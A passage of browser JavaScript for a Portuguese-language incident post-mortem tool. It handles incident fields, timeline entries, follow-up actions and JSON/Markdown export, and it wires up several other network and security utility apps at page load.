                    <div class="flex flex-wrap items-center justify-between gap-2 px-3 py-2 rounded-xl bg-white dark:bg-slate-900 border border-slate-200/70 dark:border-slate-800 text-xs">
                        <div class="min-w-0">
                            <div class="font-bold">${esc(a.task)}</div>
                            <div class="text-[10px] text-slate-400">Owner: ${esc(a.owner)} · Prazo: ${esc(a.due || '--')}</div>
                        </div>
                        <div class="flex items-center gap-1.5">
                            <button type="button" data-inc-toggle-act="${esc(a.id)}" class="px-2 py-0.5 rounded-full text-[10px] font-bold ${a.status === 'Concluído' ? 'bg-emerald-500/15 text-emerald-600' : 'bg-amber-500/15 text-amber-700 dark:text-amber-300'}">${esc(a.status)}</button>
                            <button type="button" data-inc-del-act="${esc(a.id)}" class="text-slate-400 hover:text-rose-500 text-[10px]"><i class="fas fa-times"></i></button>
                        </div>
                    </div>
                `).join('') || '<div class="text-xs text-slate-400">Sem ações de acompanhamento.</div>';
            }
        },

        bindEvents() {
            this.load();
            document.getElementById('inc-search-input')?.addEventListener('input', e => {
                this.state.searchQuery = e.target.value || '';
                this.render();
            });
            document.getElementById('inc-new-btn')?.addEventListener('click', () => {
                const nowIso = new Date().toISOString().slice(0, 16);
                const ni = { id: uid('inc'), title: 'Novo Incidente', severity: 'SEV-3', startedAt: nowIso, detectedAt: nowIso, resolvedAt: '', impact: '', rootCause: '', resolution: '', timeline: [], actions: [] };
                this.state.incidents.unshift(ni);
                this.state.activeId = ni.id;
                this.save();
                this.render();
            });
            document.getElementById('inc-archive-list')?.addEventListener('click', e => {
                const b = e.target.closest('[data-inc-pick]');
                if (b) { this.state.activeId = b.dataset.incPick; this.render(); }
            });

            const fieldBind = [
                ['inc-title-inp', 'title'], ['inc-sev-select', 'severity'],
                ['inc-start-inp', 'startedAt'], ['inc-detect-inp', 'detectedAt'], ['inc-resolve-inp', 'resolvedAt'],
                ['inc-impact-inp', 'impact'], ['inc-root-inp', 'rootCause'], ['inc-res-inp', 'resolution']
            ];
            fieldBind.forEach(([id, key]) => {
                document.getElementById(id)?.addEventListener('input', e => {
                    const inc = this.getActive();
                    if (!inc) return;
                    inc[key] = e.target.value;
                    this.save();
                    if (['startedAt', 'detectedAt', 'resolvedAt'].includes(key)) {
                        document.getElementById('inc-kpi-mttd').textContent = this.diffMinutes(inc.startedAt, inc.detectedAt);
                        document.getElementById('inc-kpi-mttr').textContent = this.diffMinutes(inc.startedAt, inc.resolvedAt);
                    }
                });
            });

            document.getElementById('inc-tl-form')?.addEventListener('submit', e => {
                e.preventDefault();
                const inc = this.getActive();
                const time = clamp(document.getElementById('inc-tl-time')?.value || '', 16) || new Date().toLocaleTimeString('pt-BR', { hour: '2-digit', minute: '2-digit' });
                const note = clamp(document.getElementById('inc-tl-note')?.value || '', 200);
                if (!inc || !note) return;
                inc.timeline.push({ id: uid('tl'), time, note });
                e.target.reset();
                this.save();
                this.render();
            });
            document.getElementById('inc-timeline-list')?.addEventListener('click', e => {
                const del = e.target.closest('[data-inc-del-tl]');
                const inc = this.getActive();
                if (del && inc) {
                    inc.timeline = inc.timeline.filter(t => t.id !== del.dataset.incDelTl);
                    this.save();
                    this.render();
                }
            });

            document.getElementById('inc-act-form')?.addEventListener('submit', e => {
                e.preventDefault();
                const inc = this.getActive();
                const task = clamp(document.getElementById('inc-act-task')?.value || '', 160);
                const owner = clamp(document.getElementById('inc-act-owner')?.value || 'Equipe', 50);
                const due = document.getElementById('inc-act-due')?.value || '';
                if (!inc || !task) return;
                inc.actions.push({ id: uid('act'), task, owner, due, status: 'Pendente' });
                e.target.reset();
                this.save();
                this.render();
            });
            document.getElementById('inc-actions-list')?.addEventListener('click', e => {
                const inc = this.getActive();
                if (!inc) return;
                const tog = e.target.closest('[data-inc-toggle-act]');
                if (tog) {
                    const a = inc.actions.find(x => x.id === tog.dataset.incToggleAct);
                    if (a) {
                        a.status = a.status === 'Pendente' ? 'Em andamento' : (a.status === 'Em andamento' ? 'Concluído' : 'Pendente');
                        this.save();
                        this.render();
                    }
                    return;
                }
                const del = e.target.closest('[data-inc-del-act]');
                if (del) {
                    inc.actions = inc.actions.filter(x => x.id !== del.dataset.incDelAct);
                    this.save();
                    this.render();
                }
            });
            document.getElementById('inc-export-md-btn')?.addEventListener('click', () => this.exportMarkdown());
            document.getElementById('inc-export-json-btn')?.addEventListener('click', () => {
                dlFile(`societe_incidentes_${new Date().toISOString().slice(0, 10)}.json`, JSON.stringify(this.state.incidents, null, 2), 'application/json');
            });
            this.render();
        }
    };

    window.SubnetPlannerApp = SubnetPlannerApp;
    window.LogLensApp = LogLensApp;
    window.SocLogViewerApp = SocLogViewerApp;
    window.ConfigDiffApp = ConfigDiffApp;
    window.PKIToolboxApp = PKIToolboxApp;
    window.IncidentCanvasApp = IncidentCanvasApp;

    window.addEventListener('DOMContentLoaded', () => {
        SubnetPlannerApp.bindEvents();
        LogLensApp.bindEvents();
        SocLogViewerApp.bindEvents();
        ConfigDiffApp.bindEvents();
        PKIToolboxApp.bindEvents();
        IncidentCanvasApp.bindEvents();
        syncBadges();
    });
})();
